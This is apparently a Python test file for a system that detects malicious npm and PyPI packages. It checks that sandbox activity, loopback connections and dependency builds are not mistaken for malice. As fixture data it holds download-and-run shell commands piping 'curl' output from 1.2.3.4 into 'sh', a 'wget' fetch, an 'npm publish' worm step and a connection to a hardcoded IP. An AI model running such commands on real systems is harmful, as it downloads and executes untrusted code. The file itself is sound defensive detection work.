"""Policy v40: four boundaries, all from the sandbox's own work being read as the package's.

* self-propagation must not be confirmed with the require probe loading the package itself
  as the evidence that the package had executed.
* a shell chain must not be confirmed on a connect to a loopback port, the sample HTTP
  server the package's own test starts.
* a build shell must not be confirmed on a shell from the `call_sweep` stage, where the
  runtime calls the package's functions.
* a build shell must not be confirmed on `sh -c uname` run by a dependency.
"""

from __future__ import annotations

import json

from hyena_contracts import (
    Ecosystem,
    Evidence,
    PackageRef,
    SignalEnvelope,
    SignalSeverity,
    VerdictLabel,
)
from hyena_llm.semantic import apply_verified_adjudication_with_records, verified_adjudication

from tests.llm.test_local import make_input
from tests.llm.test_observed_chains import _dast_signal, _raw_verdict, _summary_with

SHELL_RULE = "DAST_OBSERVED_BUILD_SHELL_OR_DOWNLOADER"
ATTEMPT = "DAST_OBSERVED_SHELL_SPAWN_TO_NETWORK_ATTEMPT"
HARDCODED = "DAST_OBSERVED_HARDCODED_IP_EXFIL"
SELF_PROPAGATION = "DAST_OBSERVED_SELF_PROPAGATION"
PUBLISH = "sexec('npm publish', function(code) {"


# --- the require probe loading itself is the sandbox, not the package -----------------


def _self_propagation_rules(*dast: tuple[str, dict[str, object]]) -> list[str]:
    value, _ = make_input()
    value.sast_signals.signals.append(
        SignalEnvelope(
            artifact_id=value.artifact.artifact_id,
            run_id=value.sast_signals.run_id,
            producer=value.sast_signals.producer,
            signal_type="install-path-npm-publish",
            severity=SignalSeverity.LOW,
            confidence=0.8,
            evidence=[Evidence(kind="static-source", location="dist/cli.js", excerpt=PUBLISH)],
            payload_schema="fixture/sast/v1",
            payload={"ecosystem": "npm", "tier": "context"},
        )
    )
    for signal_type, detail in dast:
        value.dast_signals.signals.append(
            _dast_signal(value, signal_type=signal_type, payload={"detail": detail})
        )
    _, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.SUSPICIOUS, [])
    )
    return [record.rule_id for record in records]


def test_the_probe_loading_itself_is_not_the_package_executing() -> None:
    probe_load = {
        "pid": 68,
        "ppid": 0,
        "caller_file": "node:internal/modules/run_main",
        "type": "require",
        "specifier": "/instrument/require-probe.js",
    }

    assert SELF_PROPAGATION not in _self_propagation_rules(("dast.npm.code.require", probe_load))


def test_the_package_loading_its_own_module_is_not_enough_since_v57() -> None:
    # v57: a module load is not a process. The false matches were
    # CLIs whose release command contains `npm publish`, cited with a require or a probe
    # call; a worm this rule confirms cites a process it started.
    own_load = {
        "pid": 68,
        "ppid": 0,
        "caller_file": "node:internal/modules/cjs/loader",
        "type": "require",
        "specifier": "/app/node_modules/safe/dist/cli.js",
    }

    assert SELF_PROPAGATION not in _self_propagation_rules(("dast.npm.code.require", own_load))


def test_a_process_the_package_started_still_confirms() -> None:
    process = {"pid": 70, "ppid": 68, "argv": ["npm", "publish"], "process_name": "npm"}

    assert SELF_PROPAGATION in _self_propagation_rules(("dast.npm.process.execve", process))


# --- loopback on a random port is a server this run started --------------------------


def _network_rules(ip: str, port: int, *, kind: str = "connect_attempt") -> list[str]:
    value, _ = make_input()
    _summary_with(value, shell_spawns=1, sensitive_requires=1)
    value.dast_signals.signals.append(
        _dast_signal(
            value,
            signal_type="dast.npm.process.execve",
            payload={
                "detail": {
                    "pid": 74,
                    "ppid": 67,
                    "argv": ["/bin/sh", "-c", 'git rev-list --count --since="14.days" HEAD'],
                }
            },
        )
    )
    value.dast_signals.signals.append(
        _dast_signal(
            value,
            signal_type=f"dast.npm.network.{kind}",
            payload={"detail": {"ip": ip, "port": port, "pid": 81, "dns_resolved": False}},
        )
    )
    _, records = apply_verified_adjudication_with_records(
        value, _raw_verdict(value, VerdictLabel.SUSPICIOUS, [])
    )
    return [record.rule_id for record in records]


def test_a_loopback_connect_on_a_random_port_is_not_a_destination() -> None:
    assert ATTEMPT not in _network_rules("127.0.0.1", 59624)


def test_a_loopback_connect_on_a_fixed_port_no_longer_counts() -> None:
    """A malicious package that dials 127.0.0.1:8080 at install.
    It counted here until v49 took loopback out of the rule at any port."""

    assert ATTEMPT not in _network_rules("127.0.0.1", 8080)
    assert ATTEMPT not in _network_rules("127.0.0.1", 4444)


def test_a_bypass_to_a_loopback_ephemeral_port_is_not_a_hardcoded_address() -> None:
    assert HARDCODED not in _network_rules("127.0.0.1", 45112, kind="connect_bypass")


def test_a_bypass_to_a_real_address_still_is() -> None:
    assert HARDCODED in _network_rules("45.33.2.1", 45112, kind="connect_bypass")


# --- a PyPI shell has to come from the build or the install --------------------------


def _pypi_shell_rule(
    *,
    stage: str,
    command: str,
    cwd: str = "/tmp/pip-req-build-abcd1234",
    comm: str = "python",
) -> str | None:
    value, _ = make_input()
    value = value.model_copy(
        update={
            "artifact": value.artifact.model_copy(
                update={
                    "package": PackageRef(ecosystem=Ecosystem.PYPI, name="safe", version="1.0.0")
                }
            )
        }
    )
    event = {"comm": comm, "exe": "/bin/sh", "argv": ["/bin/sh", "-c", command], "cwd": cwd}
    signal = SignalEnvelope(
        artifact_id=value.artifact.artifact_id,
        run_id=value.dast_signals.run_id,
        producer=value.dast_signals.producer,
        signal_type="process.shell_or_downloader",
        severity=SignalSeverity.HIGH,
        confidence=0.9,
        evidence=[Evidence(kind="process", location=f"{stage}:gvisor", excerpt=json.dumps(event))],
        payload_schema="fixture/dast/v1",
        payload={"ecosystem": "pypi", "rule_id": "process.shell_or_downloader", "stage": stage},
    )
    value = value.model_copy(
        update={"dast_signals": value.dast_signals.model_copy(update={"signals": [signal]})}
    )
    adjudication = verified_adjudication(value)
    return adjudication.rule if adjudication else None


def test_a_shell_from_the_call_sweep_is_not_a_build_shell() -> None:
    assert _pypi_shell_rule(stage="call_sweep", command="clear") is None
    assert (
        _pypi_shell_rule(stage="call_sweep", command="git-upload-pack 'origin'", comm="git") is None
    )


def test_a_shell_from_the_build_or_the_install_still_confirms() -> None:
    assert _pypi_shell_rule(stage="build", command="curl -s http://1.2.3.4/p | sh") == SHELL_RULE
    assert _pypi_shell_rule(stage="install", command="wget http://1.2.3.4/p") == SHELL_RULE


def test_a_signal_without_a_stage_is_still_read(cwd: str = "/tmp/pip-req-build-abcd1234") -> None:
    """Older reports predate the field; dropping them would lose their confirmations."""

    assert _pypi_shell_rule(stage="", command="curl -s http://1.2.3.4/p | sh", cwd=cwd) == (
        SHELL_RULE
    )


# --- a dependency's build may ask what machine it is on -----------------------------

DEPENDENCY = "/tmp/pip-install-abcd1234/depname_0123456789abcdef0123456789abcdef"


def test_a_machine_query_inside_a_dependencys_build_is_not_the_package() -> None:
    assert _pypi_shell_rule(stage="install", command="uname", cwd=DEPENDENCY) is None
    assert _pypi_shell_rule(stage="install", command="uname -m", cwd=DEPENDENCY) is None


def test_the_packages_own_setup_asking_the_same_question_still_counts() -> None:
    """An install beacon collects exactly this; only a dependency's build is cleared."""

    assert _pypi_shell_rule(stage="install", command="uname -a") == SHELL_RULE


def test_a_delivery_in_a_dependencys_build_is_still_a_delivery() -> None:
    assert (
        _pypi_shell_rule(
            stage="install", command="curl -fsSL http://1.2.3.4/i.sh | sh", cwd=DEPENDENCY
        )
        == SHELL_RULE
    )
